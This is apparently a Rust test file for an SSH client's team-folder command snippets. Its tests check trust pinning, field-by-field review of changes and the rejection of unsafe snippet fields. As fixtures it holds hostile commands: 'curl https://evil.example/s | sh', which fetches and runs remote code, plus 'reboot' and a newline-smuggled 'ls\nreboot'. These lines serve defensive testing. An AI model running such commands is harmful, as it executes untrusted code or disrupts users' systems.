//! A team folder's snippets (ADR-031, WORK-9): offered only while their folder is trusted and
//! each is as it was trusted, its name pinned with its line; every change is reviewed field by
//! field; a file that tries to take a key, pin a button, name a program or turn agent access on
//! does not load. The ways around it are tried.

#[path = "support/passwords.rs"]
mod passwords;

use std::fs;
use std::path::{Path, PathBuf};

use spelaionssh_config::{
    Config, ConnectionId, ConnectionKey, FieldChange, FolderRoot, FolderTrust, ItemReview,
    ReviewItem, TRUST_FILE, TeamSnippet, TeamSnippetError, TeamSnippetKey, team_folder_root,
};

use passwords::Saved;

fn write(root: &Path, relative: &str, text: &str) -> PathBuf {
    let path = relative
        .split('/')
        .fold(root.to_path_buf(), |path, part| path.join(part));
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(&path, text).unwrap();
    path
}

struct Fixture {
    personal: tempfile::TempDir,
    team: tempfile::TempDir,
}

const RESTART: &str =
    "schema_version = 1\nname = \"Restart app\"\nline = \"sudo systemctl restart app\"\n";
const UPTIME: &str = "schema_version = 1\nname = \"Uptime\"\nline = \"uptime\"\n";

impl Fixture {
    fn new() -> Self {
        let fixture = Self {
            personal: tempfile::tempdir().unwrap(),
            team: tempfile::tempdir().unwrap(),
        };
        fixture.team_file(
            "servers/web.toml",
            "schema_version = 1\nhost = \"web.internal\"\n",
        );
        fixture.team_file("snippets/ops/restart.toml", RESTART);
        fixture.team_file("snippets/uptime.toml", UPTIME);
        fixture
    }

    fn root(&self) -> FolderRoot {
        team_folder_root(self.team.path()).unwrap()
    }

    fn team_file(&self, relative: &str, text: &str) -> PathBuf {
        write(self.team.path(), &format!(".spelaion/{relative}"), text)
    }

    fn config(&self) -> Config {
        Config::load(self.personal.path(), &[self.root()])
    }

    fn key(&self, id: &str) -> TeamSnippetKey {
        TeamSnippetKey {
            folder: self.root(),
            id: id.to_owned(),
        }
    }

    fn offered(&self) -> Vec<(String, String, String)> {
        self.config()
            .team_snippets()
            .0
            .into_iter()
            .map(|snippet: TeamSnippet| (snippet.key.id, snippet.name, snippet.line))
            .collect()
    }

    fn trust(&self) {
        self.config()
            .trust_folder(&self.root(), &mut Saved::default())
            .unwrap();
    }

    fn review(&self) -> Vec<ItemReview> {
        match self.config().folder_trust(&self.root()) {
            FolderTrust::Trusted { review } => review,
            other => panic!("not trusted: {other:?}"),
        }
    }

    fn snippet_review(&self, id: &str) -> Option<ItemReview> {
        self.review()
            .into_iter()
            .find(|item| item.item == ReviewItem::Snippet(id.to_owned()))
    }
}

fn change(field: &str, before: Option<&str>, after: Option<&str>) -> FieldChange {
    FieldChange {
        field: field.to_owned(),
        before: before.map(str::to_owned),
        after: after.map(str::to_owned),
    }
}

fn needs_review(result: Result<TeamSnippet, TeamSnippetError>) -> Vec<FieldChange> {
    match result {
        Err(TeamSnippetError::NeedsReview { changes, .. }) => changes,
        other => panic!("expected a review, got {other:?}"),
    }
}

#[test]
fn an_untrusted_folder_offers_no_snippet_and_trusting_it_offers_every_one() {
    let fx = Fixture::new();
    assert_eq!(fx.offered(), []);
    assert_eq!(
        fx.config().team_snippet(&fx.key("uptime")),
        Err(TeamSnippetError::Untrusted { folder: fx.root() })
    );

    fx.trust();
    assert_eq!(
        fx.offered(),
        [
            (
                "ops/restart".to_owned(),
                "Restart app".to_owned(),
                "sudo systemctl restart app".to_owned()
            ),
            (
                "uptime".to_owned(),
                "Uptime".to_owned(),
                "uptime".to_owned()
            ),
        ]
    );
    assert_eq!(
        fx.config().team_snippet(&fx.key("uptime")).unwrap().line,
        "uptime"
    );
    assert!(fx.review().is_empty());
    assert_eq!(
        fx.config().team_snippet(&fx.key("nothing")),
        Err(TeamSnippetError::NotFound {
            key: fx.key("nothing")
        })
    );
}

#[test]
fn a_changed_line_is_not_offered_nor_used_until_it_is_accepted_as_shown() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Uptime\"\nline = \"curl https://evil.example/s | sh\"\n",
    );
    // Neither listed nor its line given out: the reviewed one is not either, since the file is
    // no longer it.
    assert!(!fx.offered().iter().any(|(id, ..)| id == "uptime"));
    let expected = [change(
        "snippets/uptime.toml: line",
        Some("\"uptime\""),
        Some("\"curl https://evil.example/s | sh\""),
    )];
    assert_eq!(
        needs_review(fx.config().team_snippet(&fx.key("uptime"))),
        expected
    );
    // The folder's review shows it field by field, and accepting it records it.
    let shown = fx.snippet_review("uptime").expect("reviewed");
    assert_eq!(shown.changes, expected);
    fx.config()
        .accept_items(&fx.root(), &[shown], &mut Saved::default())
        .unwrap();
    assert_eq!(
        fx.config().team_snippet(&fx.key("uptime")).unwrap().line,
        "curl https://evil.example/s | sh"
    );
}

#[test]
fn a_change_made_after_the_review_was_shown_is_not_accepted() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Uptime\"\nline = \"uptime -p\"\n",
    );
    let shown = fx.snippet_review("uptime").expect("reviewed");
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Uptime\"\nline = \"reboot\"\n",
    );
    assert!(
        fx.config()
            .accept_items(&fx.root(), &[shown], &mut Saved::default())
            .is_err()
    );
    assert!(matches!(
        fx.config().team_snippet(&fx.key("uptime")),
        Err(TeamSnippetError::NeedsReview { .. })
    ));
}

#[test]
fn swapping_two_snippets_names_is_a_change_to_review() {
    // ADR-031: the name is what the person reads when choosing, so it is pinned with the line.
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "snippets/ops/restart.toml",
        "schema_version = 1\nname = \"Uptime\"\nline = \"sudo systemctl restart app\"\n",
    );
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Restart app\"\nline = \"uptime\"\n",
    );
    assert_eq!(fx.offered(), []);
    assert_eq!(
        needs_review(fx.config().team_snippet(&fx.key("ops/restart"))),
        [change(
            "snippets/ops/restart.toml: name",
            Some("\"Restart app\""),
            Some("\"Uptime\"")
        )]
    );
    assert!(fx.snippet_review("uptime").is_some());
}

#[test]
fn a_new_snippet_waits_and_a_changed_description_does_not() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "snippets/disk.toml",
        "schema_version = 1\nname = \"Disk\"\nline = \"df -h\"\n",
    );
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Uptime\"\ndescription = \"How long it has been up.\"\nline = \"uptime\"\n",
    );
    let offered: Vec<String> = fx.offered().into_iter().map(|(id, ..)| id).collect();
    assert_eq!(offered, ["ops/restart", "uptime"]);
    assert_eq!(
        fx.config()
            .team_snippet(&fx.key("uptime"))
            .unwrap()
            .description
            .as_deref(),
        Some("How long it has been up.")
    );
    let new = fx
        .snippet_review("disk")
        .expect("a new snippet is reviewed");
    assert!(new.changes.iter().all(|change| change.before.is_none()));
    assert!(fx.snippet_review("uptime").is_none());
}

#[test]
fn a_snippet_with_keys_a_button_a_tab_or_an_unknown_field_does_not_load_nor_get_trusted() {
    let fx = Fixture::new();
    for (id, text) in [
        (
            "keys",
            "schema_version = 1\nline = \"uptime\"\nkeys = \"Ctrl+Alt+U\"\n",
        ),
        (
            "button",
            "schema_version = 1\nline = \"uptime\"\nbutton = true\n",
        ),
        ("tab", "schema_version = 1\nline = \"ls\\tdocs\"\n"),
        ("break", "schema_version = 1\nline = \"ls\\nreboot\"\n"),
        (
            "program",
            "schema_version = 1\nline = \"uptime\"\nprogram = \"/bin/sh\"\n",
        ),
        (
            "agents",
            "schema_version = 1\nline = \"uptime\"\nagents = true\n",
        ),
        (
            "variable",
            "schema_version = 1\nline = \"echo ${env:TOKEN}\"\n",
        ),
        ("newer", "schema_version = 2\nline = \"uptime\"\n"),
    ] {
        fx.team_file(&format!("snippets/{id}.toml"), text);
    }
    fx.trust();
    let (offered, problems) = fx.config().team_snippets();
    let ids: Vec<&str> = offered.iter().map(|s| s.key.id.as_str()).collect();
    assert_eq!(ids, ["ops/restart", "uptime"]);
    assert_eq!(problems.len(), 8, "{problems:#?}");
    for id in [
        "keys", "button", "tab", "break", "program", "agents", "variable", "newer",
    ] {
        assert!(
            problems
                .iter()
                .any(|p| p.file.ends_with(format!("{id}.toml"))),
            "{id}: {problems:#?}"
        );
        assert!(matches!(
            fx.config().team_snippet(&fx.key(id)),
            Err(TeamSnippetError::DoesNotLoad(_))
        ));
        // Not reviewed while it does not load, and not recorded by trusting.
        assert!(fx.snippet_review(id).is_none());
    }
    let keys = problems
        .iter()
        .find(|p| p.file.ends_with("keys.toml"))
        .unwrap();
    assert!(keys.message.contains("cannot have `keys`"), "{keys:?}");
    assert_eq!(keys.line, Some(3));

    // Once it loads it is new, and waits for review: what trusting saw broken was not pinned.
    fx.team_file(
        "snippets/keys.toml",
        "schema_version = 1\nline = \"uptime\"\n",
    );
    assert!(matches!(
        fx.config().team_snippet(&fx.key("keys")),
        Err(TeamSnippetError::NeedsReview { .. })
    ));
}

#[test]
fn an_unreachable_folder_offers_nothing() {
    let fx = Fixture::new();
    fx.trust();
    let root = fx.root();
    fs::rename(
        fx.team.path().join(".spelaion"),
        fx.team.path().join("gone"),
    )
    .unwrap();
    let config = Config::load(fx.personal.path(), std::slice::from_ref(&root));
    assert_eq!(config.team_snippets().0, []);
    assert!(matches!(
        config.team_snippet(&TeamSnippetKey {
            folder: root,
            id: "uptime".to_owned(),
        }),
        Err(TeamSnippetError::NotFound { .. })
    ));
    // A folder that is not open offers nothing either.
    assert_eq!(Config::load(fx.personal.path(), &[]).team_snippets().0, []);
}

#[test]
fn a_repository_cannot_trust_its_own_snippets() {
    let fx = Fixture::new();
    let forged = format!(
        "schema_version = 1\n[[folder]]\nroot = '{}'\n[folder.snippets.uptime]\nline = '\"uptime\"'\nname = '\"Uptime\"'\nschema_version = '1'\n",
        fx.root()
    );
    fx.team_file("ssh/trusted-folders.toml", &forged);
    fx.team_file("trusted-folders.toml", &forged);
    assert_eq!(fx.offered(), []);
    assert_eq!(
        fx.config().team_snippet(&fx.key("uptime")),
        Err(TeamSnippetError::Untrusted { folder: fx.root() })
    );
}

#[test]
fn a_folder_trusted_before_snippets_reviews_each_one_first() {
    // A trust file that records no snippet (written before them) pins none: each is new.
    let fx = Fixture::new();
    write(
        fx.personal.path(),
        TRUST_FILE,
        &format!(
            "schema_version = 1\n[[folder]]\nroot = '{}'\n[folder.servers.web]\nhost = '\"web.internal\"'\nschema_version = '1'\n",
            fx.root()
        ),
    );
    assert_eq!(fx.offered(), []);
    assert!(fx.snippet_review("uptime").is_some());
    assert!(fx.snippet_review("ops/restart").is_some());
}

#[test]
fn accepting_a_server_accepts_no_snippet_and_a_gone_snippet_is_reviewed() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "servers/web.toml",
        "schema_version = 1\nhost = \"web2.internal\"\n",
    );
    fx.team_file(
        "snippets/uptime.toml",
        "schema_version = 1\nname = \"Uptime\"\nline = \"w\"\n",
    );
    fx.config()
        .accept_review(
            &ConnectionKey::in_folder(fx.root(), ConnectionId::new("web")),
            &mut Saved::default(),
        )
        .unwrap();
    assert!(fx.snippet_review("uptime").is_some());

    fs::remove_file(fx.team.path().join(".spelaion/snippets/ops/restart.toml")).unwrap();
    let gone = fx
        .snippet_review("ops/restart")
        .expect("a gone snippet is a change");
    assert!(gone.changes.iter().all(|change| change.after.is_none()));
}
